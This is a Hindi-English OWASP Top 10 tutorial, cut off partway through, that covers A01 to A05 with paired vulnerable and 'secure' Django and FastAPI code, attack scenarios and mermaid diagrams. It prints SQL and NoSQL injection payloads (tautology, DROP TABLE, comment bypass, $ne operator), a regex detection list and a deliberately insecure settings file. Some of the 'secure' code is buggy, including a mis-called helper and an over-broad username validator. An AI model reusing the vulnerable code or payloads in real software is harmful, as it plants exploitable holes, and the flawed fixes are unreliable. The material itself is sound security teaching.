# OWASP Top 10 - पूरी Detailed Guide हिंदी में 🔒

## 📚 विषय सूची
1. [OWASP क्या है?](#owasp-क्या-है)
2. [A01: Broken Access Control - पूरी व्याख्या](#a01-broken-access-control)
3. [A02: Cryptographic Failures - पूरी व्याख्या](#a02-cryptographic-failures)
4. [A03: Injection - पूरी व्याख्या](#a03-injection)
5. [A04: Insecure Design - पूरी व्याख्या](#a04-insecure-design)
6. [A05: Security Misconfiguration - पूरी व्याख्या](#a05-security-misconfiguration)
7. [A06: Vulnerable Components - पूरी व्याख्या](#a06-vulnerable-components)
8. [A07: Identification & Authentication Failures - पूरी व्याख्या](#a07-identification--authentication-failures)
9. [A08: Software & Data Integrity Failures - पूरी व्याख्या](#a08-software--data-integrity-failures)
10. [A09: Security Logging & Monitoring Failures - पूरी व्याख्या](#a09-security-logging--monitoring-failures)
11. [A10: SSRF - पूरी व्याख्या](#a10-ssrf)
12. [Learning Shortcuts & Memory Tricks](#learning-shortcuts--memory-tricks)
13. [Architecture Diagrams](#architecture-diagrams)

---

## OWASP क्या है?

OWASP का मतलब है **Open Web Application Security Project**. ये एक non-profit community है जो web applications की security पर काम करती है। OWASP Top 10 उन 10 सबसे critical security risks की list है जो web applications में पाए जाते हैं।

```mermaid
graph TD
    A[OWASP Foundation] --> B[Research]
    A --> C[Tools]
    A --> D[Documentation]
    A --> E[Community]
    
    B --> F[Top 10 List]
    B --> G[Cheat Sheets]
    
    C --> H[ZAP Proxy]
    C --> I[Dependency Check]
    
    D --> J[Best Practices]
    D --> K[Testing Guides]
    
    F --> L[Web App Security]
```

---

## A01: Broken Access Control

### 🤔 क्या है Broken Access Control?
जब कोई user अपनी permission से ज्यादा access पा लेता है। मतलब, एक normal user admin का काम कर सकता है या दूसरे user का data देख सकता है।

### 🔍 Detailed Explanation:

```python
# IDOR क्या है? (Insecure Direct Object Reference)

"""
IDOR का मतलब: जब आप सीधे object के ID से access कर लेते हैं
Example: /profile/123 - 123 ID वाला profile
"""

# ❌ VULNERABLE CODE - IDOR Example
from django.http import JsonResponse
from django.contrib.auth.models import User

def view_profile_vulnerable(request, user_id):
    """
    ये code vulnerable है क्योंकि:
    - कोई authentication check नहीं
    - कोई ownership check नहीं
    - कोई role check नहीं
    """
    try:
        # सीधे database से user ले लिया
        user = User.objects.get(id=user_id)
        
        # बिना check किये data return कर दिया
        return JsonResponse({
            'username': user.username,
            'email': user.email,
            'is_staff': user.is_staff,
            'last_login': user.last_login
        })
    except User.DoesNotExist:
        return JsonResponse({'error': 'User not found'}, status=404)

# ✅ SECURE CODE - Proper Access Control
from django.contrib.auth.decorators import login_required
from django.core.exceptions import PermissionDenied

@login_required
def view_profile_secure(request, user_id):
    """
    Secure code में:
    - Authentication check
    - Authorization check
    - Proper error handling
    """
    try:
        # User को authenticate होना चाहिए
        if not request.user.is_authenticated:
            return JsonResponse({'error': 'Login karo pehle'}, status=401)
        
        # User को अपना ही profile देखना चाहिए या admin होना चाहिए
        if request.user.id != user_id and not request.user.is_staff:
            raise PermissionDenied("Yeh profile tum nahi dekh sakte!")
        
        user = User.objects.get(id=user_id)
        
        # Sensitive data filter karo
        return JsonResponse({
            'username': user.username,
            # Email sirf owner/admin ko
            'email': user.email if request.user.is_staff else None,
            'is_active': user.is_active,
            # Timestamp sirf admin ko
            'last_login': user.last_login if request.user.is_staff else None
        })
        
    except User.DoesNotExist:
        return JsonResponse({'error': 'User not found'}, status=404)
    except PermissionDenied as e:
        return JsonResponse({'error': str(e)}, status=403)
```

### 🏗️ Architecture Diagram:

```mermaid
graph TD
    subgraph "Broken Access Control Architecture"
        A[User Request] --> B{Authentication Check}
        B -->|No| C[401 Unauthorized]
        B -->|Yes| D{Authorization Check}
        
        D -->|Not Owner| E[403 Forbidden]
        D -->|Is Owner| F[Access Resource]
        D -->|Is Admin| F
        
        F --> G{Resource Type}
        G -->|Sensitive Data| H[Filter Data]
        G -->|Public Data| I[Full Access]
        
        H --> J[Return Response]
        I --> J
    end
    
    subgraph "Common Attack Vectors"
        K[IDOR] --> L[/user/123]
        M[Privilege Escalation] --> N[User → Admin]
        O[Missing Function Check] --> P[/admin/panel]
    end
```

### 📝 Real Attack Scenario:

```python
"""
IDOR Attack - Real Scenario

User A (ID: 100) tries to access User B's (ID: 101) data
"""

# Attacker's request
GET /api/user/101/profile HTTP/1.1
Host: example.com
Cookie: session=user100_session

# Vulnerable Response
HTTP/1.1 200 OK
{
    "username": "user101",
    "email": "user101@email.com",
    "credit_card": "****-****-****-1234",  # ❌ Sensitive data leak!
    "orders": [...]
}

# Secure Response
HTTP/1.1 403 Forbidden
{
    "error": "You don't have permission to view this profile"
}
```

### 🛡️ Prevention Checklist:

| Control | Implementation | Django Way |
|---------|----------------|------------|
| Authentication | User login check | `@login_required` |
| Object Ownership | User ID match | `obj.user == request.user` |
| Role-based Access | Admin/staff check | `request.user.is_staff` |
| Function-level Security | Permission decorators | `@permission_required` |
| Rate Limiting | Prevent brute force | `django-ratelimit` |

---

## A02: Cryptographic Failures

### 🤔 क्या है Cryptographic Failures?
जब sensitive data को properly encrypt न किया जाए, weak algorithms use किए जाएं, या keys को सुरक्षित न रखा जाए।

### 🔍 Detailed Explanation:

```python
# Cryptographic Failures - Deep Dive

# ❌ BAD PRACTICE - Weak Cryptography
import hashlib
import base64

class WeakCrypto:
    """
    Ye code vulnerable क्यों है:
    - MD5 का use (broken algorithm)
    - No salt in hashing
    - Hardcoded keys
    - Weak encryption
    """
    
    # ❌ Hardcoded secret - BAD!
    SECRET_KEY = "mysecretkey123"
    
    @staticmethod
    def hash_password_weak(password):
        # MD5 is broken - collisions possible!
        return hashlib.md5(password.encode()).hexdigest()
    
    @staticmethod
    def encrypt_weak(data):
        # Base64 is encoding, not encryption!
        return base64.b64encode(data.encode()).decode()
    
    @staticmethod
    def decrypt_weak(data):
        return base64.b64decode(data).decode()

# ✅ GOOD PRACTICE - Strong Cryptography
import bcrypt
from cryptography.fernet import Fernet
from django.conf import settings
import os

class StrongCrypto:
    """
    Secure code में:
    - Strong algorithms (bcrypt, AES)
    - Salt use hota hai
    - Keys env variables में
    - Proper key management
    """
    
    @staticmethod
    def hash_password_strong(password):
        """
        bcrypt का use:
        - Salt automatically generate hota hai
        - Work factor adjustable
        - Slow by design (brute force मुश्किल)
        """
        # Generate salt and hash
        salt = bcrypt.gensalt(rounds=12)  # 12 rounds of work factor
        hashed = bcrypt.hashpw(password.encode(), salt)
        return hashed.decode()
    
    @staticmethod
    def verify_password(password, hashed):
        """Password verify with constant-time comparison"""
        return bcrypt.checkpw(password.encode(), hashed.encode())
    
    @staticmethod
    def encrypt_sensitive(data):
        """
        Fernet (symmetric encryption) का use:
        - AES-128 in CBC mode
        - PKCS7 padding
        - HMAC for authentication
        """
        # Key from environment variable
        key = os.environ.get('ENCRYPTION_KEY')
        if not key:
            key = Fernet.generate_key()
            print(f"⚠️ Save this key: {key.decode()}")
        
        f = Fernet(key)
        encrypted = f.encrypt(data.encode())
        return encrypted.decode()
    
    @staticmethod
    def decrypt_sensitive(encrypted_data):
        key = os.environ.get('ENCRYPTION_KEY')
        if not key:
            raise ValueError("Encryption key not found!")
        
        f = Fernet(key)
        decrypted = f.decrypt(encrypted_data.encode())
        return decrypted.decode()
```

### 🏗️ Encryption Architecture:

```mermaid
graph TB
    subgraph "Data Lifecycle"
        A[Sensitive Data] --> B{In Transit}
        A --> C{At Rest}
        A --> D{In Memory}
    end
    
    subgraph "In Transit Security"
        B --> E[TLS 1.3]
        E --> F[Perfect Forward Secrecy]
        F --> G[Certificate Pinning]
    end
    
    subgraph "At Rest Security"
        C --> H[Database Encryption]
        C --> I[File Encryption]
        H --> J[AES-256]
        I --> J
        J --> K[Key Management]
    end
    
    subgraph "Key Management"
        K --> L[HSM]
        K --> M[Environment Vars]
        K --> N[Key Rotation]
        K --> O[Access Control]
    end
    
    subgraph "In Memory"
        D --> P[Secure String]
        P --> Q[Zero After Use]
        P --> R[No Swap/Core Dump]
    end
```

### 📝 Real Attack Scenarios:

```python
# Attack Scenario 1: Weak Password Hashing

"""
Attacker database leak se hashed passwords चुरा लेता है
MD5 hashes को seconds में crack कर सकता है
"""

# ❌ Weak MD5 hash
md5_hash = hashlib.md5("password123".encode()).hexdigest()
# Result: "482c811da5d5b4bc6d497ffa98491e38"
# Attacker rainbow table से तुरंत पता लगा लेगा

# ✅ Strong bcrypt hash
bcrypt_hash = bcrypt.hashpw("password123".encode(), bcrypt.gensalt())
# Result: "$2b$12$LQR9Tx8.7nHc1xZ5Y5Y5Y5Y5Y5Y5Y5Y5Y5Y5Y5Y5Y5Y5Y5Y5Y"
# Attacker को crack करने में सालों लग जाएंगे
```

```python
# Attack Scenario 2: Weak Encryption

from cryptography.fernet import Fernet
import base64

# ❌ Bad: Base64 "encryption"
credit_card = "4111111111111111"
bad_encryption = base64.b64encode(credit_card.encode())
# ये तो सिर्फ encoding है, encryption नहीं!
# Attacker base64 decode करके original value पा सकता है

# ✅ Good: Proper encryption
key = Fernet.generate_key()
f = Fernet(key)
good_encryption = f.encrypt(credit_card.encode())
# Without key, attacker कुछ नहीं कर सकता
```

### 🛡️ Prevention Checklist:

| Layer | Requirement | Implementation |
|-------|------------|----------------|
| Transit | TLS 1.2+ | HTTPS everywhere |
| Storage | AES-256 | Database encryption |
| Hashing | bcrypt/Argon2 | Password hashing |
| Keys | HSM/Env vars | No hardcoding |
| Algorithms | Modern only | No MD5/SHA1 |

---

## A03: Injection

### 🤔 क्या है Injection?
जब attacker malicious input डालकर application को धोखा देता है। SQL injection सबसे common है, लेकिन NoSQL, OS command, LDAP injection भी होते हैं।

### 🔍 Detailed Explanation:

```python
# SQL Injection - Deep Dive

# ❌ VULNERABLE CODE - String Concatenation
def search_products_vulnerable(request):
    """
    ये code vulnerable क्यों है:
    - User input सीधे SQL में concatenate हो रहा है
    - Attacker ' OR '1'='1 जैसा input दे सकता है
    - Database drop तक कर सकता है!
    """
    from django.db import connection
    
    product_name = request.GET.get('name', '')
    
    # ❌ DANGER: SQL Injection!
    query = f"SELECT * FROM products WHERE name LIKE '%{product_name}%'"
    
    with connection.cursor() as cursor:
        cursor.execute(query)  # Attacker ka code execute हो जाएगा!
        results = cursor.fetchall()
    
    return JsonResponse({'products': results})

"""
Attacker क्या कर सकता है:

1. Data Theft:
   Input: ' OR '1'='1
   Query: SELECT * FROM products WHERE name LIKE '%' OR '1'='1%'
   Result: Saare products mil jाएंगे!

2. Data Destruction:
   Input: '; DROP TABLE products; --
   Query: SELECT * FROM products WHERE name LIKE '%'; DROP TABLE products; --%'
   Result: Products table delete हो जाएगी!

3. Authentication Bypass:
   Input: admin' --
   Query: SELECT * FROM users WHERE username = 'admin' --' AND password = 'x'
   Comment ke baad ka code ignore हो जाएगा!
"""

# ✅ SECURE CODE - Django ORM
def search_products_secure(request):
    """
    Django ORM automatically:
    - Parameters को escape करता है
    - SQL injection से बचाता है
    - Type checking करता है
    """
    from django.db.models import Q
    
    product_name = request.GET.get('name', '')
    
    # ORM uses parameterized queries
    products = Product.objects.filter(
        Q(name__icontains=product_name) |  # Case-insensitive search
        Q(description__icontains=product_name)
    ).values('id', 'name', 'price')
    
    return JsonResponse({'products': list(products)})

# देखो ORM कैसे safe query बनाता है:
# SELECT * FROM products 
# WHERE (name LIKE %s OR description LIKE %s) 
# Params: ['%' + product_name + '%', '%' + product_name + '%']
```

```python
# Advanced SQL Injection Protection

from django.db import connection
from django.utils.encoding import force_str
import re

class SQLInjectionProtection:
    """
    Extra security layers for SQL protection
    """
    
    # SQL injection patterns
    SQL_PATTERNS = [
        r'(\bSELECT\b.*\bFROM\b)',
        r'(\bINSERT\b.*\bINTO\b)',
        r'(\bUPDATE\b.*\bSET\b)',
        r'(\bDELETE\b.*\bFROM\b)',
        r'(\bDROP\b.*\bTABLE\b)',
        r'(\bUNION\b.*\bSELECT\b)',
        r'--',
        r';',
        r'/\*.*\*/',
    ]
    
    @classmethod
    def is_sql_injection(cls, input_string):
        """Check if input contains SQL injection patterns"""
        if not isinstance(input_string, str):
            return False
        
        input_upper = input_string.upper()
        
        for pattern in cls.SQL_PATTERNS:
            if re.search(pattern, input_upper, re.IGNORECASE):
                return True
        
        # Check for quote imbalance
        if input_string.count("'") % 2 != 0:
            return True
            
        return False
    
    @classmethod
    def sanitize_input(cls, input_string):
        """Sanitize user input"""
        if cls.is_sql_injection(input_string):
            raise ValueError("SQL injection attempt detected!")
        
        # Remove dangerous characters
        dangerous = ["'", '"', ';', '--', '/*', '*/']
        for char in dangerous:
            input_string = input_string.replace(char, '')
        
        return input_string

# Use in views
def search_with_extra_protection(request):
    try:
        product_name = request.GET.get('name', '')
        
        # Extra protection layer
        safe_name = SQLInjectionProtection.sanitize_input(product_name)
        
        # ORM still primary protection
        products = Product.objects.filter(name__icontains=safe_name)
        
        return JsonResponse({'products': list(products.values())})
    
    except ValueError as e:
        # Log the attack attempt
        logger.warning(f"SQL injection attempt: {product_name} from {request.META['REMOTE_ADDR']}")
        return JsonResponse({'error': 'Invalid input'}, status=400)
```

### 🏗️ Injection Attack Architecture:

```mermaid
sequenceDiagram
    participant Attacker
    participant WebApp
    participant Database
    participant WAF
    
    Note over Attacker,Database: SQL Injection Attack Flow
    
    Attacker->>WebApp: GET /search?name=test' OR '1'='1
    Note over Attacker: Tautology Attack
    
    WebApp->>WAF: Request with payload
    WAF-->>WebApp: Blocked! (if WAF present)
    
    WebApp->>Database: SELECT * FROM products WHERE name LIKE '%test' OR '1'='1%'
    Note over WebApp: ❌ Vulnerable - No parameterization
    
    Database-->>WebApp: Returns ALL products!
    WebApp-->>Attacker: Saara data leak!
    
    Note over Attacker: Second Attack
    
    Attacker->>WebApp: GET /search?name=test'; DROP TABLE users; --
    Note over Attacker: Destructive Attack
    
    WebApp->>Database: SELECT * FROM products WHERE name LIKE '%test'; DROP TABLE users; --%'
    Note over Database: ❌ Users table dropped!
    
    Note over Attacker: But with ORM...
    
    Attacker->>WebApp: GET /search?name=test' OR '1'='1
    WebApp->>Database: SELECT * FROM products WHERE name LIKE '%test\' OR \'1\'=\'1%'
    Note over WebApp: ✅ ORM escaped quotes!
    Database-->>WebApp: No results (search for literal string)
    WebApp-->>Attacker: Empty results
```

### 📝 NoSQL Injection Example:

```python
# MongoDB Injection - FastAPI Example

from fastapi import FastAPI, HTTPException
from pydantic import BaseModel
import motor.motor_asyncio

app = FastAPI()
client = motor.motor_asyncio.AsyncIOMotorClient('mongodb://localhost:27017')
db = client.test

# ❌ VULNERABLE - NoSQL Injection
@app.get("/users/vulnerable")
async def get_user_vulnerable(username: str):
    """
    Vulnerable क्यों?
    - Attacker username: {"$ne": null} दे सकता है
    - MongoDB operator inject कर सकता है
    """
    collection = db.users
    
    # ❌ User input सीधे query में!
    query = {"username": username}
    user = await collection.find_one(query)
    
    return user

"""
Attack Example:
GET /users/vulnerable?username={"$ne": null}

Query becomes: {"username": {"$ne": null}}
Result: First user mil जाएगा! (Authentication bypass)
"""

# ✅ SECURE - Input Validation
from bson.json_util import loads
import json

class UsernameQuery(BaseModel):
    username: str
    
    @validator('username')
    def validate_username(cls, v):
        # No special characters
        if not v.replace('_', '').isalnum():
            raise ValueError('Username mein sirf alphanumeric characters!')
        
        # No MongoDB operators
        if '$' in v or any(op in v for op in ['ne', 'gt', 'lt', 'in']):
            raise ValueError('Invalid username format')
        
        return v

@app.get("/users/secure")
async def get_user_secure(query: UsernameQuery = Depends()):
    """
    Secure implementation:
    - Input validation
    - No operators in query
    - Type checking
    """
    collection = db.users
    
    # Safe query - no operators
    user = await collection.find_one({"username": query.username})
    
    if not user:
        raise HTTPException(status_code=404, detail="User not found")
    
    # Remove sensitive fields
    user.pop('password', None)
    user.pop('credit_card', None)
    
    return user
```

### 🛡️ Injection Prevention Matrix:

| Injection Type | Risk | Prevention | Django/FastAPI Tool |
|---------------|------|------------|---------------------|
| SQL | Data theft, deletion | ORM, parameterized queries | Django ORM |
| NoSQL | Auth bypass | Input validation, schema validation | Pydantic models |
| Command | RCE | No shell commands, shlex.quote | subprocess with list |
| LDAP | Auth bypass | Escape special chars | ldap3 with escaping |
| XML | XXE attacks | Disable external entities | defusedxml |

---

## A04: Insecure Design

### 🤔 क्या है Insecure Design?
जब application की architecture और design में ही security flaws हों। ये coding mistakes नहीं, बल्कि design level की problems हैं।

### 🔍 Detailed Explanation:

```python
# Insecure Design - Deep Dive

"""
Insecure Design के Examples:
1. No rate limiting on password reset
2. Predictable resource IDs
3. Business logic flaws
4. Missing security controls in design
"""

# ❌ BAD DESIGN - No Rate Limiting
class PasswordResetVulnerable:
    """
    Design flaw: कोई rate limiting नहीं
    Attacker 1000 reset emails भेज सकता है
    """
    
    def request_password_reset(self, email):
        # No check for number of requests
        # Attacker can spam!
        token = generate_reset_token()
        send_email(email, token)
        return {"message": "Reset email sent"}

# ✅ GOOD DESIGN - With Rate Limiting
from django.core.cache import cache
from datetime import datetime, timedelta
import hashlib

class PasswordResetSecure:
    """
    Secure design में:
    - Rate limiting per email/IP
    - Token expiration
    - Request logging
    """
    
    def __init__(self):
        self.max_requests_per_hour = 3
        self.cache_timeout = 3600  # 1 hour
    
    def _get_cache_key(self, email, ip):
        """Unique cache key for rate limiting"""
        data = f"{email}:{ip}:{datetime.now().hour}"
        return f"password_reset:{hashlib.md5(data.encode()).hexdigest()}"
    
    def can_request_reset(self, email, ip):
        """Check if user can request password reset"""
        cache_key = self._get_cache_key(email, ip)
        
        # Get current count
        count = cache.get(cache_key, 0)
        
        if count >= self.max_requests_per_hour:
            return False, "Too many requests. Ek ghante mein try karo."
        
        # Increment count
        cache.set(cache_key, count + 1, self.cache_timeout)
        return True, "OK"
    
    def request_password_reset(self, email, request):
        """Secure password reset request"""
        ip = request.META.get('REMOTE_ADDR')
        
        # Rate limit check
        can_request, message = self.can_request_reset(email, ip)
        if not can_request:
            # Log suspicious activity
            logger.warning(f"Password reset spam from {ip} for {email}")
            return {"error": message}, 429
        
        # Generate secure token
        token = self.generate_secure_token(email)
        
        # Store token with expiry
        cache.set(f"reset_token:{token}", email, timeout=1800)  # 30 mins
        
        # Send email (queue it for performance)
        send_password_reset_email.delay(email, token)
        
        return {"message": "Password reset email sent"}, 200
    
    def generate_secure_token(self, email):
        """Generate unpredictable token"""
        import secrets
        import hmac
        
        # Combine random + email + timestamp
        random_part = secrets.token_urlsafe(32)
        timestamp = str(datetime.now().timestamp())
        
        # HMAC for integrity
        message = f"{email}:{timestamp}:{random_part}"
        signature = hmac.new(
            settings.SECRET_KEY.encode(),
            message.encode(),
            hashlib.sha256
        ).hexdigest()[:16]
        
        return f"{timestamp}:{random_part}:{signature}"
```

```python
# ❌ BAD DESIGN - Predictable IDs
class OrderVulnerable:
    """
    Design flaw: Auto-incrementing IDs
    - /order/1, /order/2, /order/3
    - Attacker सारे orders scrape कर सकता है
    - Business intelligence leak
    """
    
    class Order(models.Model):
        id = models.AutoField(primary_key=True)  # Predictable!
        user = models.ForeignKey(User, on_delete=models.CASCADE)
        amount = models.DecimalField(max_digits=10, decimal_places=2)
        created_at = models.DateTimeField(auto_now_add=True)

# ✅ GOOD DESIGN - UUIDs
import uuid

class OrderSecure(models.Model):
    """
    Secure design:
    - UUID use (unpredictable)
    - No sequential IDs
    - Extra validation
    """
    
    id = models.UUIDField(
        primary_key=True,
        default=uuid.uuid4,
        editable=False
    )
    order_number = models.CharField(
        max_length=20,
        unique=True,
        editable=False
    )
    user = models.ForeignKey(User, on_delete=models.CASCADE)
    amount = models.DecimalField(max_digits=10, decimal_places=2)
    status = models.CharField(max_length=20, choices=ORDER_STATUS)
    created_at = models.DateTimeField(auto_now_add=True)
    
    def save(self, *args, **kwargs):
        """Generate human-readable order number"""
        if not self.order_number:
            # Format: ORD-2024-00001
            year = timezone.now().year
            last_order = OrderSecure.objects.filter(
                created_at__year=year
            ).order_by('-created_at').first()
            
            if last_order and last_order.order_number:
                last_num = int(last_order.order_number.split('-')[-1])
                new_num = last_num + 1
            else:
                new_num = 1
            
            self.order_number = f"ORD-{year}-{new_num:05d}"
        
        super().save(*args, **kwargs)
```

```python
# ❌ BAD DESIGN - Business Logic Flaw
class CouponSystemVulnerable:
    """
    Design flaw: Coupon multiple times apply kar sakte hain
    """
    
    def apply_coupon(self, user, coupon_code, order_id):
        """Vulnerable coupon application"""
        coupon = Coupon.objects.get(code=coupon_code)
        order = Order.objects.get(id=order_id)
        
        # ❌ No check if already applied
        # ❌ No per-user limit
        # ❌ No expiry check
        
        order.discount = coupon.discount
        order.save()
        return {"discount_applied": coupon.discount}

# ✅ GOOD DESIGN - Complete Business Logic
from django.db import transaction
from django.utils import timezone
from django.db.models import F

class CouponSystemSecure:
    """
    Secure design includes:
    - Usage limits
    - Expiry checks
    - Atomic operations
    - Audit trail
    """
    
    @transaction.atomic
    def apply_coupon(self, user, coupon_code, order_id):
        """Apply coupon with all business rules"""
        
        # Get order with lock
        order = Order.objects.select_for_update().get(
            id=order_id,
            user=user,
            status='pending'
        )
        
        # Check if coupon already applied
        if order.coupon_applied:
            raise ValueError("Coupon already applied!")
        
        # Get and validate coupon
        try:
            coupon = Coupon.objects.select_for_update().get(
                code=coupon_code,
                is_active=True,
                valid_from__lte=timezone.now(),
                valid_to__gte=timezone.now()
            )
        except Coupon.DoesNotExist:
            raise ValueError("Invalid or expired coupon!")
        
        # Check usage limits
        if coupon.max_uses and coupon.used_count >= coupon.max_uses:
            raise ValueError("Coupon usage limit reached!")
        
        # Check per-user limit
        if coupon.max_uses_per_user:
            user_uses = Order.objects.filter(
                user=user,
                coupon=coupon,
                status='completed'
            ).count()
            
            if user_uses >= coupon.max_uses_per_user:
                raise ValueError("Aap is coupon ka use kar chuke hain!")
        
        # Check minimum order amount
        if order.total < coupon.min_order_amount:
            raise ValueError(f"Minimum order amount: ₹{coupon.min_order_amount}")
        
        # Apply discount
        discount_amount = min(
            order.total * coupon.discount_percentage / 100,
            coupon.max_discount_amount or float('inf')
        )
        
        order.discount = discount_amount
        order.coupon_applied = True
        order.coupon = coupon
        order.save()
        
        # Update coupon usage
        coupon.used_count = F('used_count') + 1
        coupon.save()
        
        # Create audit log
        AuditLog.objects.create(
            user=user,
            action='COUPON_APPLIED',
            details={
                'coupon': coupon_code,
                'discount': float(discount_amount),
                'order': order_id
            }
        )
        
        return {
            'coupon': coupon_code,
            'discount': discount_amount,
            'new_total': order.total - discount_amount
        }
```

### 🏗️ Secure Design Architecture:

```mermaid
graph TB
    subgraph "Design Phase Security"
        A[Requirements] --> B[Threat Modeling]
        B --> C[STRIDE Analysis]
        C --> D[Security Controls]
        
        B --> E[Data Flow Diagrams]
        E --> F[Trust Boundaries]
        F --> G[Security Zones]
    end
    
    subgraph "Security Controls by Layer"
        H[Presentation Layer] --> H1[Input Validation]
        H --> H2[CSRF Tokens]
        H --> H3[Rate Limiting]
        
        I[Business Layer] --> I1[Authorization]
        I --> I2[Business Rules]
        I --> I3[Audit Logs]
        
        J[Data Layer] --> J1[Encryption]
        J --> J2[Access Control]
        J --> J3[Backup/Restore]
    end
    
    subgraph "Design Patterns"
        K[Circuit Breaker]
        L[Bulkhead]
        M[Rate Limiter]
        N[Retry with Backoff]
        O[Idempotency Keys]
    end
    
    G --> H
    G --> I
    G --> J
```

### 📝 Real Design Flaws:

```python
# Real World Example: Banking Application

"""
Scenario: Money Transfer Feature
"""

# ❌ BAD DESIGN - Race Condition Vulnerable
class MoneyTransferVulnerable:
    """
    Design flaws:
    1. No transaction isolation
    2. Race condition possible
    3. No idempotency
    4. Insufficient validation
    """
    
    def transfer_money(self, from_account, to_account, amount):
        # Check balance
        if from_account.balance >= amount:
            # Race condition here!
            from_account.balance -= amount
            to_account.balance += amount
            
            from_account.save()
            to_account.save()
            
            return {"success": True}
        
        return {"error": "Insufficient balance"}

"""
Attack Scenario:
1. User A has ₹1000
2. Attacker sends 10 parallel requests for ₹1000 transfer
3. All pass due to race condition!
4. User loses ₹9000 (negative balance)
"""

# ✅ GOOD DESIGN - All Security Patterns
from django.db import transaction
import time
import hashlib

class MoneyTransferSecure:
    """
    Secure design includes:
    1. Database transactions
    2. Idempotency keys
    3. Rate limiting
    4. Audit trail
    5. Business validation
    """
    
    def __init__(self):
        self.daily_limit = 100000  # ₹1 lakh
        self.max_transaction = 50000  # ₹50k
        self.cooldown_seconds = 60
    
    def generate_idempotency_key(self, request):
        """Generate unique key for request"""
        data = f"{request.user.id}:{request.path}:{int(time.time()/3600)}"
        return hashlib.sha256(data.encode()).hexdigest()
    
    @transaction.atomic
    def transfer_money(self, request, from_account, to_account, amount, idempotency_key):
        """Secure money transfer"""
        
        # 1. Idempotency check
        if Transaction.objects.filter(idempotency_key=idempotency_key).exists():
            return {"error": "Duplicate transaction"}, 409
        
        # 2. Rate limiting per user
        cache_key = f"transfer:{request.user.id}:{int(time.time()/60)}"
        transfers_last_minute = cache.get(cache_key, 0)
        
        if transfers_last_minute >= 3:
            return {"error": "Too many transfers. Wait karo."}, 429
        
        # 3. Business validation
        if amount > self.max_transaction:
            return {"error": f"Max ₹{self.max_transaction} per transaction"}, 400
        
        # 4. Daily limit check
        today_start = timezone.now().replace(hour=0, minute=0, second=0)
        total_today = Transaction.objects.filter(
            from_account=from_account,
            created_at__gte=today_start
        ).aggregate(total=models.Sum('amount'))['total'] or 0
        
        if total_today + amount > self.daily_limit:
            return {"error": "Daily limit exceeded"}, 400
        
        # 5. Lock accounts for update
        from_acct = Account.objects.select_for_update().get(id=from_account.id)
        to_acct = Account.objects.select_for_update().get(id=to_account.id)
        
        # 6. Balance check
        if from_acct.balance < amount:
            return {"error": "Insufficient balance"}, 400
        
        # 7. Perform transfer
        from_acct.balance -= amount
        to_acct.balance += amount
        
        from_acct.save()
        to_acct.save()
        
        # 8. Create transaction record
        transaction = Transaction.objects.create(
            from_account=from_account,
            to_account=to_account,
            amount=amount,
            idempotency_key=idempotency_key,
            status='completed'
        )
        
        # 9. Update rate limit counter
        cache.incr(cache_key)
        cache.expire(cache_key, 60)
        
        # 10. Audit log
        AuditLog.objects.create(
            user=request.user,
            action='MONEY_TRANSFER',
            details={
                'from': from_account.id,
                'to': to_account.id,
                'amount': amount,
                'transaction_id': transaction.id
            }
        )
        
        return {
            'success': True,
            'transaction_id': transaction.id,
            'new_balance': from_acct.balance
        }
```

---

## A05: Security Misconfiguration

### 🤔 क्या है Security Misconfiguration?
जब application, server, database, ya framework की settings secure न हों। Jaise debug mode on, default credentials, verbose errors, unnecessary features enable.

### 🔍 Detailed Explanation:

```python
# Security Misconfiguration - Deep Dive

# ❌ BAD CONFIGURATION - Production mein Debug On
# settings.py - DANGEROUS!

"""
Ye configuration dangerous क्यों है:
1. DEBUG=True - Error details leak karta hai
2. ALLOWED_HOSTS=['*'] - Any domain can host
3. No security headers
4. Default database credentials
5. CORS misconfigured
"""

DEBUG = True  # ❌ Production mein kabhi nahi!

ALLOWED_HOSTS = ['*']  # ❌ Host header injection possible!

DATABASES = {
    'default': {
        'ENGINE': 'django.db.backends.postgresql',
        'NAME': 'mydb',
        'USER': 'postgres',  # ❌ Default user
        'PASSWORD': 'postgres',  # ❌ Default password
        'HOST': 'localhost',
        'PORT': '5432',
    }
}

# ❌ No security middleware
MIDDLEWARE = [
    'django.middleware.common.CommonMiddleware',
    # SecurityMiddleware missing!
    # CSRF missing!
]

# ✅ SECURE CONFIGURATION - Production Ready
# settings.py - SECURE!

import os
from django.core.exceptions import ImproperlyConfigured

def get_env_variable(var_name):
    """Get environment variable or raise exception"""
    try:
        return os.environ[var_name]
    except KeyError:
        error_msg = f"Set the {var_name} environment variable"
        raise ImproperlyConfigured(error_msg)

# 1. Debug must be False
DEBUG = False

# 2. Allowed hosts - specific domains only
ALLOWED_HOSTS = [
    'yourdomain.com',
    'www.yourdomain.com',
    'api.yourdomain.com',
]

# 3. Database - credentials from environment
DATABASES = {
    'default': {
        'ENGINE': 'django.db.backends.postgresql',
        'NAME': get_env_variable('DB_NAME'),
        'USER': get_env_variable('DB_USER'),
        'PASSWORD': get_env_variable('DB_PASSWORD'),
        'HOST': get_env_variable('DB_HOST'),
        'PORT': get_env_variable('DB_PORT', '5432'),
        'OPTIONS': {
            'sslmode': 'require',  # Encrypted connection
        },
        'CONN_MAX_AGE': 60,  # Persistent connections
    }
}

# 4. Security Middleware (Order matters!)
MIDDLEWARE = [
    'django.middleware.security.SecurityMiddleware',  # Security headers
    'django.contrib.sessions.middleware.SessionMiddleware',
    'django.middleware.common.CommonMiddleware',
    'django.middleware.csrf.CsrfViewMiddleware',  # CSRF protection
    'django.contrib.auth.middleware.AuthenticationMiddleware',
    'django.middleware.clickjacking.XFrameOptionsMiddleware',  # Clickjacking
    'csp.middleware.CSPMiddleware',  # Content Security Policy
]

# 5. HTTPS Settings
SECURE_SSL_REDIRECT = True
SECURE_HSTS_SECONDS = 31536000  # 1 year
SECURE_HSTS_INCLUDE_SUBDOMAINS = True
SECURE_HSTS_PRELOAD = True
SECURE_PROXY_SSL_HEADER = ('HTTP_X_FORWARDED_PROTO', 'https')

# 6. Cookie Security
SESSION_COOKIE_SECURE = True  # Only HTTPS
SESSION_COOKIE_HTTPONLY = True  # No JavaScript access
SESSION_COOKIE_SAMESITE = 'Lax'  # CSRF protection
SESSION_COOKIE_AGE = 86400  # 24 hours
SESSION_EXPIRE_AT_BROWSER_CLOSE = True

CSRF_COOKIE_SECURE = True
CSRF_COOKIE_HTTPONLY = True
CSRF_USE_SESSIONS = True

# 7. Security Headers
SECURE_BROWSER_XSS_FILTER = True
SECURE_CONTENT_TYPE_NOSNIFF = True
X_FRAME_OPTIONS = 'DENY'  # No iframe embedding

# 8. Content Security Policy
CSP_DEFAULT_SRC = ("'self'",)
